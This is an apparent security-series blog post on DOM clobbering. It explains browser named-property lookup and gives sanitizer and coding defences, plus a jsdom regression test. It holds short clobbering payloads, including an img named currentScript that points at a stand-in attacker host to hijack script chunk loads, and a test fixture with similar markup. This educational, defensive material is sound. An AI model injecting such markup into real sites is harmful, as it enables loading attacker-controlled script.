---
title: "PortSwigger — DOM Clobbering: Preventing Global Window Property Shadowing"
description: "Sanitizing HTML id/name attributes and avoiding implicit global lookups — practical walkthrough, root-cause analysis, and defensive engineering checklist."
pubDate: "2024-11-12"
slug: "portswigger-dom-clobbering-and-namespace-hygiene"
category: "Web"
series: "portswigger"
seriesOrder: 18
difficulty: "Advanced"
tags: ["portswigger", "web", "xss", "prototype-pollution"]
officialUrl: "https://portswigger.net/web-security"
featured: false
comments: true
readingTime: 7
---

Most HTML sanitizers spend all their energy blocking `<script>`, inline `onerror` handlers, and `javascript:` URIs. Yet a completely inert `<a id="defaultAvatar">` tag—containing zero scripts and zero event attributes—can still hijack JavaScript execution before application code even reads its first config object. That mechanic, known as **DOM Clobbering**, falls directly out of legacy named-property lookup rules baked into the HTML Living Standard.

![Suisei Book](/assets/images/picoctf/suisei-4.gif)

---

## The Named Properties Lookup Chain in Browsers

Under the HTML specification, `Window` and `Document` expose certain DOM elements as properties by name or ID. When JavaScript evaluates an expression like `window.defaultAvatar` or falls back to an undeclared global variable, the engine walks a specific resolution chain:

```text
  JS property read: window.defaultAvatar
    │
    ├─ 1. Own property on window (e.g., var / explicit window.x = ...) ──> returns JS value
    │
    ├─ 2. WindowProperties / Named Properties Object (DOM lookup!)
    │       ├─ Single <el id="defaultAvatar">     ──> HTMLElement
    │       └─ Multiple <el id="defaultAvatar">  ──> HTMLCollection
    │
    └─ 3. Window.prototype / EventTarget / Object.prototype ──> undefined
```

Why does this quirk exist in modern browsers at all? In the late 1990s, web pages routinely referenced `<form name="login">` as `window.login` or `document.login` instead of calling `document.getElementById()`. To avoid breaking millions of legacy pages, the HTML Living Standard formalized the **WindowProxy named properties object** (`[[GetOwnProperty]]` fallback) and **Document named property getters**. Because those hooks sit *behind* own properties and lexical module bindings (`const`/`let`)—but *ahead* of `Window.prototype` and `undefined`—any uninitialized configuration property becomes fair game for injected HTML markup.

Crucially, `window` named access matches **any element with an `id` attribute**, as well as `<embed>`, `<form>`, `<img>`, and `<object>` elements carrying a `name` attribute. Meanwhile, `document.<prop>` matches `<embed>`, `<form>`, `<iframe>`, `<img>`, and `<object>` elements by `name` (and by `id` on `<img>`, `<form>`, and `<object>` when non-empty). An `<iframe name="x">` is particularly tricky because `window.x` resolves directly to the child frame's `WindowProxy`, letting an attacker reference `window.x.y` once the `srcdoc` HTML inside that iframe finishes parsing.

Problems hit whenever application code relies on an uninitialized global property for configuration or feature flags:

```javascript
// Vulnerable pattern: relies on an undeclared global property
function renderUserBadge(commentHtml) {
  const container = document.getElementById('comments');
  container.innerHTML = sanitizeBasicHtml(commentHtml);

  // If window.defaultAvatar was never declared before rendering comments,
  // an injected <a id="defaultAvatar"> shadows it and skips the || fallback!
  const config = window.defaultAvatar || { avatar: '/assets/default-avatar.png' };
  const img = document.createElement('img');
  img.src = config.avatar;
  container.appendChild(img);
}
```

Notice a subtle distinction in modern JavaScript: lexical `const` or `let` bindings in an ES module (or top-level `<script>`) live in the declarative environment record, **before** the global `window` object is consulted. Only `var` declarations that weren't initialized, or explicit property lookups like `window.foo` and `document.currentScript`, fall down into the DOM named-property layer. Even inside a module, however, referencing `globalThis.cfg` or checking `'cfg' in window` still triggers the DOM named-properties lookup, and third-party analytics or legacy `<script defer>` bundles frequently read unprefixed `window.*` flags before modules finish initializing.

---

## Multi-Level Property Trees, String Coercion, and Form Shadowing

A single `<a id="x" href="https://...">` gives you a controllable string when coerced—because `HTMLAnchorElement.prototype.toString()` returns the resolved `href` attribute. To populate nested properties like `config.avatar` or `config.cdn.url`, DOM clobbering exploits two structural features of the DOM:

1. **Duplicate `id` attributes produce an `HTMLCollection`:** When two elements share `id="defaultAvatar"`, `window.defaultAvatar` becomes an `HTMLCollection`. Any `name` attribute on one of those elements becomes a named property on that collection (`window.defaultAvatar.avatar`). Notice that `HTMLCollection` also supports numeric indexing (`window.defaultAvatar[0]`), and if multiple elements share the same `name`, accessing `window.defaultAvatar.avatar` returns the first match or a nested collection depending on the DOM interface.
2. **`<form>` and `<output>` elements build deeper trees:** An `<form id="cfg"><input id="env" name="api">` exposes `window.cfg.api` without needing duplicate IDs, and combining an `<iframe name="x" srcdoc="...">` lets gadgets reach three or more levels deep once the frame loads. Better yet, `<output>` elements inside a `<form>` coerce cleanly or expose nested attributes without triggering obvious form-submission behavior.

```html
<!-- Lab inspection markup demonstrating two-element HTMLCollection clobbering -->
<a id="defaultAvatar"></a>
<a id="defaultAvatar" name="avatar" href="https://assets.example.test/custom.png"></a>

<script>
  console.log(window.defaultAvatar instanceof HTMLCollection); // true
  console.log(String(window.defaultAvatar.avatar));
  // Output: "https://assets.example.test/custom.png"
</script>
```

Two real-world variants are easy to miss during code review:

- **Shadowing DOM APIs on `<form>` elements:** Every named control inside a `<form>` (`<input>`, `<button>`, `<select>`, `<textarea>`, `<fieldset>`, `<output>`) is attached directly as an own/named property on the `HTMLFormElement` instance, **ahead of `Element.prototype`**. If a custom client-side sanitizer iterates `form.attributes` or checks `form.nodeName`, injecting `<form><input name="attributes"><input name="nodeName"></form>` replaces `form.attributes` with the `<input>` node—breaking the sanitizer loop or bypassing tag checks altogether. Even `form.submit()` or `form.action` can be shadowed by `<input name="submit">` or `<input name="action">`, breaking CSRF token submitters and form-validation wrappers.
- **Clobbering `document.currentScript` for dynamic script loaders:** Bundlers like Webpack and Vite sometimes read `document.currentScript.src` to compute `publicPath` for lazy-loaded chunks. Injecting `<img name="currentScript" src="https://attacker.invalid/chunk.js">` before the loader runs shadows `document.currentScript` with an `HTMLImageElement` whose `.src` property points off-origin—redirecting subsequent dynamic `import()` chunk fetches to attacker-controlled JavaScript!
- **Coercion tricks without `javascript:` URIs:** When a sink reads `String(el)` or concatenates `"" + el`, almost all DOM elements stringify to `[object HTMLDivElement]`. Only `<a>` (`HTMLAnchorElement`) and `<area>` (`HTMLAreaElement`) stringify directly to their resolved `.href` URL. Even if an allowlist blocks `http:` and `https:` schemes in `href`, custom sanitizers or query parsers sometimes permit `mailto:` or `tel:` links—and an attacker can pack `mailto:foo@bar?x=...` or protocol-relative paths into an `<a>` tag to satisfy string-matching gadgets.

Also pay close attention to **HTML vs SVG/MathML namespaces** when configuring sanitizers. DOMPurify's `SANITIZE_NAMED_PROPS: true` handles standard HTML `id` and `name` attributes, but if you write custom `AFTER_SANITIZE_ATTRIBUTES` hooks or relax `USE_PROFILES` to allow inline SVG, verify that SVG `<a id="...">` elements and `xlink:href` attributes do not re-introduce unprefixed identifiers or bypass your attribute filter. In strict rich-text surfaces such as comments, bios, and Markdown previews, disabling `<svg>`, `<math>`, `<form>`, and `<iframe>` altogether removes the vast majority of multi-level clobbering gadgets before JavaScript ever touches the container.

---

## Namespace Hygiene in Sanitizers and Application Code

Defending against DOM clobbering requires blocking untrusted named-property collisions at sanitization time and eliminating unsafe global lookups in JavaScript runtime code.

First, configure **DOMPurify** with `SANITIZE_NAMED_PROPS: true`. That single flag prefixes every `id` and `name` attribute in sanitized HTML with `user-content-` (configurable via `SANITIZE_NAMED_PROPS_PREFIX`), preserving in-page anchor jumps while making it impossible to collide with normal JavaScript identifiers like `defaultAvatar`, `currentScript`, or `appConfig`. Second, forbid `<form>` and form-control tags in rich-text contexts that don't genuinely need them.

```javascript
import DOMPurify from 'dompurify';

// 1. Keep defaults inside ES module scope (never uninitialized window properties)
const DEFAULT_AVATAR_CONFIG = Object.freeze({
  avatar: '/assets/default-avatar.png',
});

export function renderSafeComment(commentHtml, container) {
  // 2. Prefix user-controlled id & name attributes via SANITIZE_NAMED_PROPS
  const cleanHtml = DOMPurify.sanitize(commentHtml, {
    SANITIZE_NAMED_PROPS: true,
    FORBID_TAGS: ['form', 'input', 'button', 'select', 'textarea', 'object', 'embed'],
  });

  container.innerHTML = cleanHtml;

  // 3. If reading a shared global config, verify it is a plain object—not a DOM Node/Collection
  const rawConfig = globalThis.appAvatarConfig;
  const isPlainConfig =
    rawConfig !== null &&
    typeof rawConfig === 'object' &&
    !(rawConfig instanceof Node) &&
    !(rawConfig instanceof HTMLCollection) &&
    Object.getPrototypeOf(rawConfig) === Object.prototype;

  const safeConfig =
    isPlainConfig && typeof rawConfig.avatar === 'string'
      ? rawConfig
      : DEFAULT_AVATAR_CONFIG;

  const img = document.createElement('img');
  img.src = safeConfig.avatar;
  container.appendChild(img);
}
```

If you maintain a custom DOM walker or analytics script that inspects arbitrary elements on a page, **never** read `.attributes`, `.children`, or `.nodeName` directly off an unknown `Element` that might be a `<form>`. Instead, invoke the prototype descriptor explicitly:

```javascript
const getNodeName = Object.getOwnPropertyDescriptor(Node.prototype, 'nodeName').get;
const getAttributes = Object.getOwnPropertyDescriptor(Element.prototype, 'attributes').get;

// Safe even on <form><input name="attributes"><input name="nodeName"></form>
const tag = getNodeName.call(el);
const attrs = getAttributes.call(el);
```

---

## Automated Regression Testing and CSP Defense-in-Depth

You can test both `HTMLCollection` clobbering and `<form>` API shadowing directly in CI using Node and `jsdom`:

```javascript
import { JSDOM } from 'jsdom';
import createDOMPurify from 'dompurify';

const { window } = new JSDOM('');
const DOMPurify = createDOMPurify(window);

const payload = `
  <a id="defaultAvatar"></a>
  <a id="defaultAvatar" name="avatar" href="https://untrusted.example/x.png"></a>
  <img name="currentScript" src="https://untrusted.example/loader.js">
  <form id="apiConfig"><input name="attributes"><input name="endpoint" value="https://untrusted.example"></form>
`;

const clean = DOMPurify.sanitize(payload, {
  SANITIZE_NAMED_PROPS: true,
  FORBID_TAGS: ['form', 'input'],
});

window.document.body.innerHTML = clean;
console.assert(window.defaultAvatar === undefined, 'defaultAvatar must not be clobbered');
console.assert(window.document.currentScript === null, 'currentScript must not be clobbered');
console.assert(window.apiConfig === undefined, 'apiConfig must not be clobbered');
console.log('DOM clobbering regression test passed:', clean.replace(/\s+/g, ' ').trim());
```

```bash
$ node test-dom-clobbering.mjs
DOM clobbering regression test passed: <a id="user-content-defaultAvatar"></a> <a href="https://untrusted.example/x.png" name="user-content-avatar" id="user-content-defaultAvatar"></a> <img src="https://untrusted.example/loader.js" name="user-content-currentScript">
```

---

## Production Hardening & Detection

- **Enable `SANITIZE_NAMED_PROPS: true`:** Prefix all user-controlled `id` and `name` attributes in DOMPurify, and disallow `<form>`/`<input>`/`<embed>`/`<object>` in user-generated HTML.
- **Avoid undeclared `window` and `document` lookups:** Keep app configuration in ES module `const` exports, initialize any required `window` namespaces before user HTML enters the DOM, and assert `!(val instanceof Node) && !(val instanceof HTMLCollection)` when reading shared globals.
- **Use prototype getters in DOM utilities:** Read `nodeName`, `attributes`, and `tagName` via `Node.prototype` / `Element.prototype` property descriptors whenever traversing untrusted markup.
- **Layer CSP and Trusted Types:** Enforce `script-src 'nonce-...' 'strict-dynamic'` alongside `require-trusted-types-for 'script'` so even if a clobbered URL reaches a dynamic script loader or `innerHTML` sink, the browser blocks unapproved script execution and emits CSP violation reports to your telemetry endpoint. Tracking `violated-directive` spikes against `/csp-report` alongside unit-level sanitizer fuzzing gives you early warning whenever a new third-party widget introduces an unexpected global fallback.

Until next time — **Otsumachi!!** 💙☄️✨

![Otsumachi](/assets/images/behemoth/sui.gif)
